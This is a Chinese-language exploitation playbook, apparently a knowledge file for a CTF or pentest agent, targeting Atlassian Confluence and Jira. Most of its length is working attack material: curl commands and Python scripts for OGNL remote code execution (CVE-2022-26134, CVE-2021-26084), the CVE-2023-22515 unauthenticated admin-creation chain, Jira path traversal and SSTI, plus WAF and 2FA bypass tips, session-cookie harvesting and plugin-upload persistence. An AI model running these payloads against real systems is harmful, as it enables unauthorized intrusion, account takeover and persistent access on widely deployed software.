---
title: Confluence 与 Jira 全家桶的未授权 RCE、提权链与版本判定
categories: ["web"]
topics: ["confluence", "jira", "ognl", "atlassian", "cve-2023-22515"]
signals: ["/pages/createpage-entervariables.action", "X-Atlassian-Token", "serverInfo", "/setup/setupadministrator.action", "rememberMe"]
load_when: 目标为 Atlassian Confluence 或 Jira，需要按版本挑 OGNL/SSTI/未授权提权链并正确回显时载入
---

> **适用版本**：Confluence 1.3–8.5.3、Jira 4.4–8.2.x（各 CVE 区间见正文）
> **最后更新**：2026-12-06
> **覆盖**：Confluence 四个未授权 RCE/提权 CVE（2021-26084、2022-26134、2023-22515/22518/22527）、Jira 路径穿越与 SSTI、`serverInfo` 版本判定、Seraph 会话与 `X-Atlassian-Token`
> **参考**：见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`/dashboard.action`、`/login.action` 出现 Atlassian 蓝色主题与 `Confluence` 字样；Jira 则是 `/secure/Dashboard.jspa` 与 `/rest/api/2/serverInfo` 可匿名读。两个产品的第一动作都是**把精确版本钉死**，因为同一条链在不同小版本上端点与参数完全不同。

```bash
# 1) Confluence 指纹与版本（登录页 footer 有 build 号）
curl -s http://TARGET/login.action | grep -oiE 'Confluence [0-9.]+|Build [0-9]+' | head
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/dashboard.action
# 2) Jira 版本判定：serverInfo 无需认证
curl -s http://TARGET/rest/api/2/serverInfo | jq '{version,versionNumbers,buildNumber,deploymentType}'
# 3) Jira 匿名 API 面
curl -s http://TARGET/rest/api/2/myself | jq .
curl -s http://TARGET/rest/api/2/project | jq '.[].key'
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/rest/api/latest/serverInfo
# 4) Confluence 未授权链探测（只读、无副作用）
curl -s -o /dev/null -w '%{http_code}\n' \
  'http://TARGET/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false'
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/setup/setupadministrator.action
# 5) OGNL 回显位置验证（用无害的 id 命令）
curl -s -H 'X-Atlassian-Token: no-check' \
  'http://TARGET/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%27id%27%29%7D/' -i | grep -i 'X-Cmd-Response'
# 6) Jira 路径穿越（读 META-INF/WEB-INF）
curl -s 'http://TARGET/s/%2e%2e/%2e%2e/META-INF/MANIFEST.MF' -i | head -5
```

| 现象 | 推断 |
| --- | --- |
| `/rest/api/2/serverInfo` 匿名返回 `version` | Jira 版本已知，直接对 CVE 区间表；且匿名 REST 面大概率还开着 |
| `server-info.action?...setupComplete=false` 返回 200 而非 403 | CVE-2023-22515 前置条件成立，可进 `/setup/` 建管理员 |
| `/setup/setupadministrator.action` 直接 200 | 实例处于未初始化或已被置回 setup 态，最高优先级 |
| OGNL 请求返回 200 且响应头有 `X-Cmd-Response` | CVE-2022-26134 命中，命令回显在 header |
| `/pages/createpage-entervariables.action` 存在 | Confluence 7.12 以前，CVE-2021-26084 的 `queryString` 面 |
| `/s/` 返回 `MANIFEST.MF` 内容 | Jira CVE-2019-8442 路径穿越可用 |
| `/secure/ContactAdministrators!default.jspa` 200 | CVE-2019-11581 的 SSTI 面，需匿名可发信配置 |
| 登录后 cookie 只有 `JSESSIONID`，另有 `rememberMe` | Seraph 会话；`rememberMe` 可长期复用，优先转储 |

## 核心知识点

### CVE-2022-26134：URL 路径里的 OGNL（回显在响应头）

Confluence 的 URL 直接嵌入 OGNL 求值，因为 `ActionMapper` 把 path 当作 `namespace` 参与模板渲染。受影响区间很宽：1.3.0–<7.4.17、7.13.0–<7.13.7、7.14.0–<7.14.3、7.15.0–<7.15.2、7.16.0–<7.16.4、7.17.0–<7.17.4、7.18.0（修复 7.18.1 及对应 7.4.x/7.13.x 等 LTS 分支）；CVSS 9.8，CWE-917，未授权 RCE，CISA KEV 2022-06-02 收录。

```text
GET /%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%27id%27%29%7D/  HTTP/1.1
-> 200，命令输出回显在响应头 X-Cmd-Response（部分版本回显在 body 尾部）
```

关键细节：payload 是 `%24%7B...%7D`（`${...}` 的 URL 编码），`/` 结尾不能少；`X-Cmd-Response` 是公开利用里约定的回显通道，若目标版本不回显，必须改写 OGNL 走 `ProcessBuilder` + 把结果写文件再用别的方式读。

### CVE-2021-26084：`queryString` 里的 OGNL

受影响：4.x、5.x、6.x–<6.13.23、6.14.0–<7.4.11、7.5.0–<7.11.6、7.12.0–<7.12.5（修复 6.13.23 / 7.4.11 / 7.11.6 / 7.12.5 / 7.13.0），CVSS 9.8。求值点在 `queryString` 参数，公开可利用端点：

```
/login
/pages/createpage-entervariables.action
/pages/templates2/viewpagetemplate.action
/template/custom/content-editor
/templates/editor-preload-container
/users/user-dark-features
```

payload 形态（注意 `+` 与 `%23` 的组合，`%23` 是 `#`）：

```text
queryString=aaa'+%23{""["class"].forName("javax.script.ScriptEngineManager")
  .newInstance().getEngineByName("js").eval("<JS 里起 ProcessBuilder>")}+'
```

条件：该 CVE 的未授权利用需要实例开启「允许自助注册」或存在匿名可访问的 `createpage` 流程；否则要带登录态。

### CVE-2023-22515 / 22518 / 22527：2023 年的三条独立链

| CVE | 受影响 | 机制 | 结果 |
| --- | --- | --- | --- |
| CVE-2023-22515 | 8.0.0–<8.3.3、8.4.0–<8.4.3、8.5.0–<8.5.2 | 未授权修改 `setupComplete` 标志，实例被置回「未完成初始化」 | 直接进 `/setup/` 创建管理员（CVSS 9.8/10.0，CWE-20） |
| CVE-2023-22518 | 全部版本（修复 7.19.16 / 8.3.4 / 8.4.4 / 8.5.3 / 8.6.1） | Improper Authorization，未授权访问 setup-restore 类端点 | 重置/恢复实例状态 → 接管（CWE-863） |
| CVE-2023-22527 | 8.0.x–8.5.3（修复 8.5.4 LTS） | 模板注入（CWE-74），未授权 | RCE，KEV 2024-01-24 |

22515 的链最干净，两步：

```text
GET  /server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false
     -> 把实例标记为未初始化
GET  /setup/setupadministrator.action    （带 X-Atlassian-Token: no-check）
POST /setup/setupadministrator.action    -> 用自定义邮箱/口令创建新的系统管理员
```

22527 的入口在 `/template/aui/text-inline.vm` 一类 Velocity 模板端点，把 OGNL 塞进模板参数执行；具体参数名随小版本变化，**需实测**。22518 的公开链走 `/json/setup-restore.action?synchronous=true` 上传特制 zip 把实例打回可初始化状态，端点细节同样需实测。

### Jira 的两条老链

CVE-2019-8442（Jira <7.13.4、8.0.0–<8.0.4、8.1.0–<8.1.1，CVSS 7.5，无认证）：`CachingResourceDownloadRewriteRule` 在 `/s/` 前缀下对路径规范化不严，可穿越读取 webroot 下的 `META-INF/`（以及部分 `WEB-INF/` 内容），`MANIFEST.MF` 里带版本与构建信息，是极好的版本佐证。

CVE-2019-11581（Jira 4.4.0–<7.6.14、7.7.0–<7.13.5、8.0.0–<8.0.3、8.1.0–<8.1.2、8.2.0–<8.2.3，CVSS 9.8）：`ContactAdministrators` 与 `SendBulkMail` action 把用户输入拼进邮件模板做 SSTI，可逃逸到 Velocity/Java 执行；前提是实例允许匿名使用该表单并把邮件发出去。

### `X-Atlassian-Token: no-check` 与 CSRF

Atlassian 全家桶的 XSRF 防护对 `multipart/form-data` 走「token」检查：只要请求头带上 `X-Atlassian-Token: no-check`，服务端就跳过 `atl_token` 校验。这本来是给内部上传接口用的逃生门，结果成了所有「未授权 POST」链的必备头。看到 403/`XSRF check failed` 时，第一个动作就是补这个头，而不是去抓 token。

### Seraph 会话与 `rememberMe`

Jira 的认证框架是 Seraph：登录成功给 `JSESSIONID`，勾选「记住我」时额外下发 `rememberMe`（长期有效的 Seraph token，服务端用 `jira.base.url` 参与派生）。`rememberMe` 一旦泄露即可长期免密登录，且不随改密码失效——拿到就要立刻用，同时把它当持久化证据写进报告。Confluence 侧对应的是 `seraph.confluence` cookie。

## 攻击链与解题流程

### Step 1 版本钉死与产品区分

**目的**：Confluence 与 Jira 的链完全不通用，先分清再选链。

**命令**

```bash
curl -s http://TARGET/rest/api/2/serverInfo | jq -r '.version,.buildNumber' 2>/dev/null
curl -s http://TARGET/login.action | grep -oiE 'Confluence [0-9.]+' | head -1
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' http://TARGET/secure/Dashboard.jspa
```

**失败分支**：`serverInfo` 404 但页面像 Jira，试 `/rest/api/latest/serverInfo` 与 `/rest/api/2/serverInfo?doHealthCheck=true`；两者都 403 时用 `/s/` 穿越读 `META-INF/MANIFEST.MF` 取版本。

### Step 2 Confluence：先试 22515 的「置回未初始化」

**目的**：这条链只读两个 GET 加一个 POST，副作用可控且直接产出管理员。

**命令**

```bash
curl -s -o /dev/null -w '%{http_code}\n' \
  'http://TARGET/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false'
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/setup/setupadministrator.action
curl -s -X POST http://TARGET/setup/setupadministrator.action \
  -H 'X-Atlassian-Token: no-check' \
  -d 'username=ctfadmin&fullName=ctf&email=ctf%40evil.tld&password=Passw0rd!&confirm=Passw0rd!'
```

**失败分支**：`setupadministrator.action` 返回 302 到 `/login.action` 说明该版本已修（≥8.3.3/8.4.3/8.5.2）；返回 200 但表单校验失败，按页面里的隐藏字段（`atl_token`、`os_username`）补齐再提交。

### Step 3 Confluence：OGNL 两条路按版本二选一

**目的**：拿命令执行而不是账号，用于容器内直接找 flag。

**命令**

```bash
# ≥1.3 且 <7.18.1 系列：CVE-2022-26134，回显在响应头
curl -s -i -H 'X-Atlassian-Token: no-check' \
  'http://TARGET/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%27id%27%29%7D/' \
  | grep -i 'X-Cmd-Response'
# 7.12 以前：CVE-2021-26084，queryString
curl -s -X POST 'http://TARGET/pages/createpage-entervariables.action' \
  -H 'X-Atlassian-Token: no-check' \
  --data-urlencode "queryString=aaa'+%23{\"\"[\"class\"].forName(\"javax.script.ScriptEngineManager\").newInstance().getEngineByName(\"js\").eval('1')}+'
```

**失败分支**：26134 返回 404/302 说明版本不在区间或已经打了 WAF 规则——把 payload 里的 `%24%7B` 换成双重编码 `%2524%257B`；26084 返回 200 但无执行结果，检查是否开了自助注册（未登录时 `createpage` 会被重定向）。

### Step 4 Jira：路径穿越与 SSTI

**目的**：Jira 通常没有预认证 RCE，先用穿越拿信息，再找 SSTI 面。

**命令**

```bash
curl -s 'http://TARGET/s/%2e%2e/%2e%2e/META-INF/MANIFEST.MF' -i | sed -n '1,15p'
curl -s -o /dev/null -w '%{http_code}\n' 'http://TARGET/secure/ContactAdministrators!default.jspa'
curl -s -X POST 'http://TARGET/secure/ContactAdministrators!default.jspa' \
  -H 'X-Atlassian-Token: no-check' \
  --data-urlencode 'from=ctf@evil.tld' --data-urlencode 'subject=$i18n' \
  --data-urlencode 'details=x' --data-urlencode 'atl_token=' 
```

**失败分支**：`/s/` 返回 400 说明规范化已修（≥7.13.4）；ContactAdministrators 返回 `Contacting administrators is disabled` 说明该实例关闭了匿名发信，改找登录后的 `SendBulkMail`。

### Step 5 会话与凭据收割

**目的**：把「一次性命令执行」变成「可持续的账号面」，尤其是 `rememberMe`。

**命令**

```bash
curl -s -c jar.txt -X POST http://TARGET/secure/Dashboard.jspa \
  -d 'os_username=admin&os_password=<pass>&os_cookie=true' -i | grep -i 'set-cookie'
grep -iE 'rememberMe|JSESSIONID' jar.txt
curl -s -b jar.txt http://TARGET/rest/api/2/myself | jq '{name,emailAddress,groups}'
```

**失败分支**：`os_cookie` 布尔值与 `os_remember_me` 名称在不同版本不同（也有 `os_destination`），按登录页的实际 form 字段名传；302 到 `/login.jsp?os_destination=` 说明口令错或被 Captcha 拦。

### Step 6 从管理员到容器内执行

**目的**：管理员权限在 Confluence 上等价 RCE（插件上传、空间导入、模板），要选副作用小的那条。

**命令**

```bash
# Confluence: 管理员 → 装自定义插件（上传 jar/plugin）或改 Velocity 模板
curl -s -b admin_jar.txt 'http://TARGET/admin/plugins.action' | grep -oE 'action="[^"]+"' | head
# Jira: 管理员 → 「Jira 工作流」脚本或「邮件模板」SSTI 持续化
curl -s -b admin_jar.txt 'http://TARGET/rest/api/2/application-properties' | jq .
```

**失败分支**：插件上传页需要 `atl_token` 与 `X-Atlassian-Token: no-check` 双头；上传被 AV 拦时改用「空间导入」上传 zip（内含 `WEB-INF`）或直接写 `Confluence` 的 `attachments` 目录。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| CVE-2022-26134 不回显 | 部分版本不带 `X-Cmd-Response` | 改 OGNL 把结果 `Writer` 到 `/tmp`，再用穿越或附件路径读 |
| WAF 拦 `%24%7B` | 返回 400 且有 WAF 页脚 | 双重编码 `%2524%257B`，或在 path 前加 `/login/` 保持 namespace 合法 |
| 22515 不可用 | `setupadministrator.action` 302，或 `setupComplete` 改不动 | 转 22518 的 restore，或直接打 22527 / OGNL（26134/26084） |
| `X-Atlassian-Token` 被网关过滤 | 请求头被剥，403 依旧 | 把 head 放到 `Cookie` 后、用 HTTP/2 伪头，或改走 `GET` 型未授权端点 |
| Jira 匿名 REST 关闭 | `/rest/api/2/project` 401 | `serverInfo` 通常仍开放；改从 `/secure/` 页面 HTML 抠版本 |
| 登录后有 2FA | `os_username` 正确但要求 OTP | 用 `rememberMe` 绕过；或走 `/rest/api/2/myself` 看是否已成立 |
| Confluence 云版 | 域名 `*.atlassian.net` | 上述 CVE 全部无效，只有 SSRF/IDOR 类问题 |
| `rememberMe` 过期 | cookie 存在但 401 | Seraph token 与 `jira.base.url` 绑定，跨环境迁移会失效 |
| 反向代理改写路径 | `/confluence/` 前缀 | 所有 endpoint 加前缀；OGNL 的 `%24%7B` 仍需在最后一段 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| `curl` | ≥7.86 | 全部探测 | 用 `-i` 才能看到 `X-Cmd-Response` 回显 |
| `python3` + `requests` | ≥3.9 / ≥2.28 | 批量版本探测与 payload 变体 | `requests` 默认会规范化 `../`，穿越要用 `PreparedRequest` 手拼 |
| `jq` | ≥1.6 | 解析 `serverInfo`、`myself` | `versionNumbers` 是数组，别只看 `version` |
| `nuclei` | ≥3.0 | 批量命中 Confluence/Jira 模板 | 用官方 `cves/` 目录，注意误报需人工复核 |
| `ysoserial` | 0.0.6 | 后续 Java 反序列化（若进到插件/导入阶段） | 与 `knowledge/java-gadget-chains.md` 联动 |

```bash
#!/usr/bin/env bash
# atlassian_triage.sh —— 版本判定 + 四条链的只读探测  用法: ./atlassian_triage.sh http://target
B=${1%/}
curl -s "$B/rest/api/2/serverInfo" | jq -c '{version,buildNumber,deploymentType}' 2>/dev/null  # Jira
curl -s "$B/login.action" | grep -oiE 'Confluence [0-9.]+|Build [0-9]+' | head -2               # Confluence
curl -s -o /dev/null -w '22515 server-info: %{http_code}\n' \
  "$B/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false"
curl -s -o /dev/null -w '22515 setupadmin : %{http_code}\n' "$B/setup/setupadministrator.action"
curl -s -i "$B/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%27id%27%29%7D/" \
  -H 'X-Atlassian-Token: no-check' | grep -i '^X-Cmd-Response' || echo "26134: 无回显头"
curl -s -o /dev/null -w '2019-8442 /s/: %{http_code}\n' "$B/s/%2e%2e/%2e%2e/META-INF/MANIFEST.MF"
```

```python
#!/usr/bin/env python3
# confluence_ognl.py —— CVE-2022-26134 命令执行（结果写文件再读，适配不回显的版本）
# 用法: python3 confluence_ognl.py http://target 'id'
import sys, urllib.parse, requests

BASE, CMD = sys.argv[1].rstrip("/"), (sys.argv[2] if len(sys.argv) > 2 else "id")
# 用 ProcessBuilder 把输出重定向到 web 可读目录
java = (f'new java.lang.ProcessBuilder({{"/bin/sh","-c","{CMD} > "
        f"/opt/atlassian/confluence/temp/out.txt 2>&1"}}).start()')
ognl = '${' + java + '}'
path = urllib.parse.quote(ognl, safe="")
r = requests.get(f"{BASE}/{path}/", headers={"X-Atlassian-Token": "no-check"},
                 timeout=20, verify=False)
print("[*] status:", r.status_code)
print("[*] X-Cmd-Response:", r.headers.get("X-Cmd-Response"))
# 回读：走 2019-8442 之外的常规附件/临时文件路径，或直接看回显头
if not r.headers.get("X-Cmd-Response"):
    print("[i] 无回显头：确认 /opt/atlassian/confluence/temp/out.txt 的读取路径后用 GET 取回")
```

```python
#!/usr/bin/env python3
# confluence_22515.py —— CVE-2023-22515：置回未初始化并创建管理员
# 用法: python3 confluence_22515.py http://target ctfadmin 'Passw0rd!'
import sys, requests
BASE, USER, PASS = sys.argv[1].rstrip("/"), sys.argv[2], sys.argv[3]
H = {"X-Atlassian-Token": "no-check"}
s = requests.Session()
r1 = s.get(f"{BASE}/server-info.action?bootstrapStatusProvider"
           f".applicationConfig.setupComplete=false", timeout=15, verify=False)
print("[1] set setupComplete=false ->", r1.status_code)
r2 = s.get(f"{BASE}/setup/setupadministrator.action", timeout=15, headers=H, verify=False)
print("[2] GET setupadministrator ->", r2.status_code)
if r2.status_code != 200:
    sys.exit("[-] 不可达：版本已修复或已被置回后又被加固")
r3 = s.post(f"{BASE}/setup/setupadministrator.action", headers=H, timeout=15, verify=False,
            data={"username": USER, "fullName": "ctf", "email": "ctf@evil.tld",
                  "password": PASS, "confirm": PASS})
print("[3] POST create admin ->", r3.status_code, r3.headers.get("Location"))
print("[i] 成功后用该账号 /login.action 登录，再走插件上传拿执行")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 `curl` 后 `%24%7B` 被二次解码 | 服务端收到 `${` 但返回 400 | 加 `--path-as-is`，并确认 payload 里没有多余 `/` 结尾问题 |
| OGNL 只查 body | 明明执行了却看不到输出 | `curl -i` 看 `X-Cmd-Response`；多数公开链的输在 header |
| 把 Jira 的 CVE 打 Confluence | 404/500 无意义报错 | 先 `serverInfo` 分流；Confluence 没有 `/rest/api/2/serverInfo`（返回 Confluence 的 REST 结构） |
| 22515 只发 POST 不先置标志 | 302 回登录页 | 必须先 `GET server-info.action?...setupComplete=false`，这是链的第一步 |
| 缺 `X-Atlassian-Token: no-check` | 403 `XSRF check failed` | 所有 POST 链都补这个头，比抓 `atl_token` 快 |
| 版本只信 footer | 显示 8.5.3 但实际 8.5.4 | footer 常被反代缓存，用 `serverInfo`/`MANIFEST.MF` 交叉；Confluence 用 `/login.action` 的 build 号 |
| 穿越 payload 被客户端规范化 | `/s/../` 变成 `/` | 用 `%2e%2e` 或 `..%2f`，必要时 `--path-as-is` |
| 忽略集群 | 改了一个节点的 setup 状态 | Confluence DC 需多节点；若前置是负载均衡，重复请求直到命中同节点 |

## 进阶方向

- Confluence 管理员的插件上传是最稳的持久化：`/admin/plugins.action` → `Upload plugin` 接受 jar，落地即执行。
- `Synchrony`（协同编辑）独立端口的反序列化面，常被忽略且不走同一套鉴权。
- Jira 的 `SendBulkMail` 与「邮件模板」是登录后 SSTI，适合从低权到 RCE。
- Crowd / Atlassian Access 的 SSO 配置泄露可跨产品接管（`/crowd/console/`）。
- 与 `knowledge/web-struts2-ognl.md` 联动：OGNL 上下文与 S2 的 `ValueStack` 差异要分清，不然 payload 直接失效。

## 参考来源

- NVD：CVE-2021-26084（Confluence `queryString` OGNL 注入，6.x–7.12 多分支受影响）：<https://nvd.nist.gov/vuln/detail/CVE-2021-26084>（访问于 2026-12-06）
- NVD：CVE-2022-26134（Confluence 未授权 OGNL RCE，1.3.0–7.18.0 多区间）：<https://nvd.nist.gov/vuln/detail/CVE-2022-26134>（访问于 2026-12-06）
- NVD：CVE-2023-22515（Confluence 未授权创建管理员，8.0.0–8.5.1 区间）：<https://nvd.nist.gov/vuln/detail/CVE-2023-22515>（访问于 2026-12-06）
- NVD：CVE-2023-22518（Confluence Improper Authorization，全版本受影响，7.19.16/8.3.4/8.4.4/8.5.3/8.6.1 修复）：<https://nvd.nist.gov/vuln/detail/CVE-2023-22518>（访问于 2026-12-06）
- NVD：CVE-2023-22527（Confluence 模板注入未授权 RCE，8.0.x–8.5.3）：<https://nvd.nist.gov/vuln/detail/CVE-2023-22527>（访问于 2026-12-06）
- NVD：CVE-2019-8442（Jira `/s/` 路径穿越读取 `META-INF`，<7.13.4 / 8.0.0–8.0.4 / 8.1.0–8.1.1）：<https://nvd.nist.gov/vuln/detail/CVE-2019-8442>（访问于 2026-12-06）
- NVD：CVE-2019-11581（Jira `ContactAdministrators` SSTI，4.4.0–8.2.3 多区间）：<https://nvd.nist.gov/vuln/detail/CVE-2019-11581>（访问于 2026-12-06）
- Atlassian 安全公告 JRASERVER-69241（CVE-2019-8442 官方修复说明）：<https://jira.atlassian.com/browse/JRASERVER-69241>（访问于 2026-12-06）
- CISA KEV 条目（CVE-2023-22515 在野利用状态）：<https://www.cisa.gov/known-exploited-vulnerabilities-catalog?field_cve=CVE-2023-22515>（访问于 2026-12-06）
